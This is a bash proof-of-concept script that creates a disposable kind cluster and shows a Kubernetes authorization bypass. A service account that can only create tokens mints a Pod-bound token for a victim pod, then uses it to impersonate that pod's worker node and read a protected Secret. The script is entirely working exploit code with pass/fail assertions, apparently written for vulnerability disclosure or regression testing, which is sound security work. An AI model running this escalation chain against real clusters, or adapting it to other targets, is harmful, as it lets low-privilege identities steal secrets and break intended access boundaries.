#!/usr/bin/env bash
set -Eeuo pipefail

: "${K8S_VERSION:?K8S_VERSION must be set}"
: "${NODE_IMAGE:?NODE_IMAGE must be set}"

CLUSTER_NAME="podbound-node-scope"
NAMESPACE="podbound-node-scope-poc"
TARGET_SA="node-agent"
MINTER_SA="token-minter"
TARGET_POD="victim-node2"
TARGET_SECRET="node2-secret"
TARGET_NODE="podbound-node-scope-worker2"
MARKER="POD_BOUND_TOKEN_CROSSES_NODE_SCOPE"

WORK_DIR="${RUNNER_TEMP:-/tmp}/podbound-node-scope"
mkdir -p "$WORK_DIR"
ADMIN_KUBECONFIG="$WORK_DIR/admin.kubeconfig"
MINTER_KUBECONFIG="$WORK_DIR/minter.kubeconfig"
UNBOUND_KUBECONFIG="$WORK_DIR/unbound.kubeconfig"
PODBOUND_KUBECONFIG="$WORK_DIR/podbound.kubeconfig"

cleanup() {
  if [[ "${KEEP_CLUSTER:-0}" != "1" ]]; then
    kind delete cluster --name "$CLUSTER_NAME" >/dev/null 2>&1 || true
  fi
}
trap cleanup EXIT

write_token_kubeconfig() {
  local user_name="$1"
  local token="$2"
  local output="$3"
  cat > "$output" <<EOF
apiVersion: v1
kind: Config
clusters:
- name: kind
  cluster:
    server: $API_SERVER
    certificate-authority-data: $CA_DATA
users:
- name: $user_name
  user:
    token: $token
contexts:
- name: $user_name
  context:
    cluster: kind
    user: $user_name
current-context: $user_name
EOF
  chmod 600 "$output"
}

expect_denied() {
  local label="$1"
  shift
  if "$@" >"$WORK_DIR/denied.out" 2>&1; then
    echo "[FAIL] $label unexpectedly succeeded"
    cat "$WORK_DIR/denied.out"
    exit 1
  fi
  if ! grep -Eqi 'forbidden|403' "$WORK_DIR/denied.out"; then
    echo "[FAIL] $label failed for an unexpected reason"
    cat "$WORK_DIR/denied.out"
    exit 1
  fi
  echo "[PASS] $label was denied with 403"
}

request_token() {
  local config="$1"
  local request_file="$2"
  local output_file="$3"
  kubectl --request-timeout=20s --kubeconfig="$config" create \
    --raw="/api/v1/namespaces/$NAMESPACE/serviceaccounts/$TARGET_SA/token" \
    -f "$request_file" > "$output_file"
  jq -er '.status.token' "$output_file"
}

echo "[INFO] Kubernetes target: $K8S_VERSION"
echo "[INFO] Kind node image: $NODE_IMAGE"

cat > "$WORK_DIR/kind.yaml" <<EOF
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
nodes:
- role: control-plane
- role: worker
- role: worker
EOF

kind create cluster \
  --name "$CLUSTER_NAME" \
  --image "$NODE_IMAGE" \
  --config "$WORK_DIR/kind.yaml" \
  --wait 180s

kind export kubeconfig --name "$CLUSTER_NAME" --kubeconfig "$ADMIN_KUBECONFIG"
export KUBECONFIG="$ADMIN_KUBECONFIG"

kubectl version --output=yaml
kubectl wait --for=condition=Ready node --all --timeout=180s

if ! kubectl get node "$TARGET_NODE" >/dev/null 2>&1; then
  echo "[FAIL] Expected Kind worker node $TARGET_NODE was not found"
  kubectl get nodes -o wide
  exit 1
fi

API_SERVER="$(kubectl config view --minify -o jsonpath='{.clusters[0].cluster.server}')"
CA_DATA="$(kubectl config view --raw --minify -o jsonpath='{.clusters[0].cluster.certificate-authority-data}')"
if [[ -z "$API_SERVER" || -z "$CA_DATA" ]]; then
  echo "[FAIL] Could not extract API server endpoint and CA from the admin kubeconfig"
  exit 1
fi

kubectl create namespace "$NAMESPACE"
kubectl -n "$NAMESPACE" create serviceaccount "$TARGET_SA"
kubectl -n "$NAMESPACE" create serviceaccount "$MINTER_SA"
kubectl -n "$NAMESPACE" create secret generic "$TARGET_SECRET" \
  --from-literal=payload="$MARKER"

# The privileged identity has no ordinary Secret read permission.
# It may only request associated-node impersonation and then GET this one Secret.
cat <<EOF | kubectl apply -f -
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: podbound-node-agent-impersonation
rules:
- apiGroups: ["authentication.k8s.io"]
  resources: ["nodes"]
  verbs: ["impersonate:associated-node"]
EOF

cat <<EOF | kubectl apply -f -
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: podbound-node-agent-impersonation
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: podbound-node-agent-impersonation
subjects:
- kind: ServiceAccount
  name: $TARGET_SA
  namespace: $NAMESPACE
EOF

cat <<EOF | kubectl apply -f -
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: podbound-node-agent-action
  namespace: $NAMESPACE
rules:
- apiGroups: [""]
  resources: ["secrets"]
  verbs: ["impersonate-on:associated-node:get"]
  resourceNames: ["$TARGET_SECRET"]
EOF

cat <<EOF | kubectl apply -f -
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: podbound-node-agent-action
  namespace: $NAMESPACE
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: Role
  name: podbound-node-agent-action
subjects:
- kind: ServiceAccount
  name: $TARGET_SA
  namespace: $NAMESPACE
EOF

# This principal may create tokens for the target ServiceAccount only.
# It has no get/list/watch access to Pods or Secrets.
cat <<EOF | kubectl apply -f -
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: podbound-token-minter
  namespace: $NAMESPACE
rules:
- apiGroups: [""]
  resources: ["serviceaccounts/token"]
  verbs: ["create"]
  resourceNames: ["$TARGET_SA"]
EOF

cat <<EOF | kubectl apply -f -
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: podbound-token-minter
  namespace: $NAMESPACE
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: Role
  name: podbound-token-minter
subjects:
- kind: ServiceAccount
  name: $MINTER_SA
  namespace: $NAMESPACE
EOF

# This Pod is assigned to worker2 and references the protected Secret.
# The token-minter cannot read this Pod or the Secret.
cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: $TARGET_POD
  namespace: $NAMESPACE
spec:
  nodeName: $TARGET_NODE
  serviceAccountName: $TARGET_SA
  restartPolicy: Always
  containers:
  - name: sleeper
    image: registry.k8s.io/pause:3.10
    imagePullPolicy: IfNotPresent
    env:
    - name: SECRET_VALUE
      valueFrom:
        secretKeyRef:
          name: $TARGET_SECRET
          key: payload
EOF

kubectl -n "$NAMESPACE" wait --for=condition=Ready "pod/$TARGET_POD" --timeout=180s
echo "[INFO] Victim Pod placement:"
kubectl -n "$NAMESPACE" get pod "$TARGET_POD" -o wide

MINTER_TOKEN="$(kubectl -n "$NAMESPACE" create token "$MINTER_SA" --duration=10m)"
write_token_kubeconfig "$MINTER_SA" "$MINTER_TOKEN" "$MINTER_KUBECONFIG"

expect_denied "token-minter cannot GET the target Pod" \
  kubectl --request-timeout=20s --kubeconfig="$MINTER_KUBECONFIG" \
  -n "$NAMESPACE" get pod "$TARGET_POD"
expect_denied "token-minter cannot GET the protected Secret" \
  kubectl --request-timeout=20s --kubeconfig="$MINTER_KUBECONFIG" \
  -n "$NAMESPACE" get secret "$TARGET_SECRET"

# An ordinary unbound token for the same ServiceAccount has no node provenance
# and must not be able to use associated-node impersonation.
cat > "$WORK_DIR/unbound-tokenrequest.json" <<EOF
{
  "apiVersion": "authentication.k8s.io/v1",
  "kind": "TokenRequest",
  "spec": {
    "expirationSeconds": 600
  }
}
EOF

UNBOUND_TOKEN="$(request_token "$MINTER_KUBECONFIG" "$WORK_DIR/unbound-tokenrequest.json" "$WORK_DIR/unbound-response.json")"
write_token_kubeconfig "$TARGET_SA-unbound" "$UNBOUND_TOKEN" "$UNBOUND_KUBECONFIG"
UNBOUND_WHOAMI="$(kubectl --request-timeout=20s --kubeconfig="$UNBOUND_KUBECONFIG" auth whoami -o json)"
if jq -e '.status.userInfo.extra["authentication.kubernetes.io/node-name"]' <<<"$UNBOUND_WHOAMI" >/dev/null; then
  echo "[FAIL] Unbound token unexpectedly contains node-name provenance"
  jq '.status.userInfo' <<<"$UNBOUND_WHOAMI"
  exit 1
fi
expect_denied "unbound target-SA token cannot impersonate worker2" \
  kubectl --request-timeout=20s --kubeconfig="$UNBOUND_KUBECONFIG" \
  --as="system:node:$TARGET_NODE" -n "$NAMESPACE" get secret "$TARGET_SECRET"

# Critical operation: the token-minter names an existing Pod as the token's
# bound object, although it has no permission to GET that Pod.
cat > "$WORK_DIR/podbound-tokenrequest.json" <<EOF
{
  "apiVersion": "authentication.k8s.io/v1",
  "kind": "TokenRequest",
  "spec": {
    "expirationSeconds": 600,
    "boundObjectRef": {
      "apiVersion": "v1",
      "kind": "Pod",
      "name": "$TARGET_POD"
    }
  }
}
EOF

PODBOUND_TOKEN="$(request_token "$MINTER_KUBECONFIG" "$WORK_DIR/podbound-tokenrequest.json" "$WORK_DIR/podbound-response.json")"
write_token_kubeconfig "$TARGET_SA-podbound" "$PODBOUND_TOKEN" "$PODBOUND_KUBECONFIG"

WHOAMI="$(kubectl --request-timeout=20s --kubeconfig="$PODBOUND_KUBECONFIG" auth whoami -o json)"
echo "[INFO] Authenticated identity and token-bound metadata:"
jq '.status.userInfo' <<<"$WHOAMI"

ACTUAL_NODE="$(jq -er '.status.userInfo.extra["authentication.kubernetes.io/node-name"][0]' <<<"$WHOAMI")"
ACTUAL_POD="$(jq -er '.status.userInfo.extra["authentication.kubernetes.io/pod-name"][0]' <<<"$WHOAMI")"
ACTUAL_POD_UID="$(jq -er '.status.userInfo.extra["authentication.kubernetes.io/pod-uid"][0]' <<<"$WHOAMI")"

if [[ "$ACTUAL_NODE" != "$TARGET_NODE" || "$ACTUAL_POD" != "$TARGET_POD" || -z "$ACTUAL_POD_UID" ]]; then
  echo "[FAIL] Pod-bound token did not carry the expected target Pod and Node metadata"
  exit 1
fi
echo "[PASS] token-mint caller created a Pod-bound token for $TARGET_POD on $TARGET_NODE without GET permission on Pods"

# The target ServiceAccount itself still has no direct Secret read permission.
expect_denied "Pod-bound target-SA token cannot GET the Secret directly" \
  kubectl --request-timeout=20s --kubeconfig="$PODBOUND_KUBECONFIG" \
  -n "$NAMESPACE" get secret "$TARGET_SECRET"

# Yet the same bearer token can impersonate the Node selected by the bound Pod,
# and the Node authorizer grants that node access because the victim Pod
# references the Secret.
RECOVERED="$(kubectl --request-timeout=20s --kubeconfig="$PODBOUND_KUBECONFIG" \
  --as="system:node:$TARGET_NODE" -n "$NAMESPACE" \
  get secret "$TARGET_SECRET" -o jsonpath='{.data.payload}')"
DECODED="$(printf '%s' "$RECOVERED" | base64 -d)"
if [[ "$DECODED" != "$MARKER" ]]; then
  echo "[FAIL] Unexpected Secret payload: $DECODED"
  exit 1
fi

echo "[PASS] Pod-bound token impersonated the remote worker's Node identity"
echo "[PASS] Node-authorized Secret read returned: $DECODED"
echo "[PROOF] token-minter had create serviceaccounts/token only; no get pods or secrets"
echo "[RESULT] Pod-bound token request crossed the intended associated-node boundary on Kubernetes $K8S_VERSION"
